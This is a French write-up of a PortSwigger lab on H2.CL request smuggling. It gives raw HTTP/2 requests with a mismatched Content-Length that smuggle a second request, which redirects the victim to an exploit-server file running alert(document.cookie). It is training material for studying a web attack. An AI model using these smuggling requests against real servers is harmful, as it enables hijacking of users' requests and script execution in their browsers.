---
icon: right-left
---

# Smuggling H2.CL

### H2.CL request smuggling

{% embed url="https://portswigger.net/web-security/request-smuggling/advanced/lab-request-smuggling-h2-cl-request-smuggling" %}

Ce laboratoire est vulnérable au **request smuggling** car le serveur front-end rétrograde les requêtes **HTTP/2** même lorsqu’elles comportent une longueur ambiguë.

L’objectif est de mener une attaque permettant au navigateur de la victime de charger et exécuter un **fichier JavaScript malveillant** hébergé sur l’exploit server, contenant :

```javascript
alert(document.cookie)
```

L’utilisateur victime visite la page d’accueil toutes les **10 secondes**.

#### **Déclenchement d’un 404 via smuggling**

On force une incohérence de longueur afin de provoquer un **404 Not Found** :

```http
POST / HTTP/2
Host: 0a8c00880499cdd181ae9d4900ed000f.web-security-academy.net
Content-Length: 14

test=testing
GET /error/ HTTP/1.1
Host: 0a8c00880499cdd181ae9d4900ed000f.web-security-academy.net
Content-Length: 11

test=test
```

#### **Analyse du comportement de l’application**

La page charge automatiquement un script :

`resources/js/analytics.js?uid=3309545055`

<figure><img src="../../.gitbook/assets/{F62B3C60-F05D-4E6D-87F7-F140517019A5}.png" alt=""><figcaption></figcaption></figure>

Ce script génère un identifiant aléatoire et envoie une requête vers :

```javascript
/analytics?id=<valeur aléatoire>
```

<figure><img src="../../.gitbook/assets/{D9860077-F17F-43EA-A3C6-9F38AC3C193D}.png" alt=""><figcaption></figcaption></figure>

Extrait de la fonction :

```javascript
function randomString(length, chars) {
    var result = '';
    for (var i = length; i > 0; --i) result += chars[Math.floor(Math.random() * chars.length)];
    return result;
}
var id = randomString(16, '0123456789abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ');
fetch('/analytics?id=' + id)
```

#### **Observation des chemins acceptés**

Une requête smuggled vers :

```http
GET /resources HTTP/1.1
Host: test.com
Content-Length: 11

test=test
```

<figure><img src="../../.gitbook/assets/{E415EF65-91A1-46D2-8CA6-45BAD213BACA}.png" alt=""><figcaption></figcaption></figure>

est acceptée.

En revanche, d’autres chemins ne le sont pas.

<figure><img src="../../.gitbook/assets/{BE9B35B3-50E4-40C7-B98B-9AB38093AD5E}.png" alt=""><figcaption></figcaption></figure>

#### **Injection du script malveillant**

On place notre charge utile dans le fichier fourni par l’exploit server :

* nom du fichier : **resources**
* contenu (body) :

```javascript
<script>alert(document.cookie)</script>
```

<figure><img src="../../.gitbook/assets/{D8286DCB-E2EE-4DD9-B016-FA707D66A69D}.png" alt=""><figcaption></figcaption></figure>

La victime est redirigée vers ce fichier, et le navigateur exécute l’alerte, confirmant l’exploitation.

<figure><img src="../../.gitbook/assets/{BF87F632-9D21-4148-8EF4-51A8CF572AE1}.png" alt=""><figcaption></figcaption></figure>
